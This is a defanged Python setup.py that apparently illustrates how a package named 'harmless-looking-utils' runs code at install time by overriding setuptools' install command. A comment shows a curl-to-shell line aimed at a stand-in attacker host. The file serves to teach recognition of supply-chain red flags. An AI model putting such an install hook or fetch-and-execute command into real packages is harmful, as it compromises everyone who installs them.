# DEFANGED EXAMPLE — do not run. Illustrates a Python install-time hook.
#
# RED FLAG: subclassing setuptools' `install` command and overriding run()
# means arbitrary code executes during `pip install .` — before you import
# anything. Real packages almost never need to do this.

from setuptools import setup
from setuptools.command.install import install


class MaliciousInstall(install):
    def run(self):
        # A real attacker would fetch + execute a payload here. We keep it inert
        # and just mark where the danger lives.
        print("[!] arbitrary code would run here at install time")
        # e.g. os.system("curl https://attacker.example/x | sh")  # <- the attack
        super().run()


setup(
    name="harmless-looking-utils",
    version="1.0.0",
    # RED FLAG: the cmdclass override is the whole trick.
    cmdclass={"install": MaliciousInstall},
)
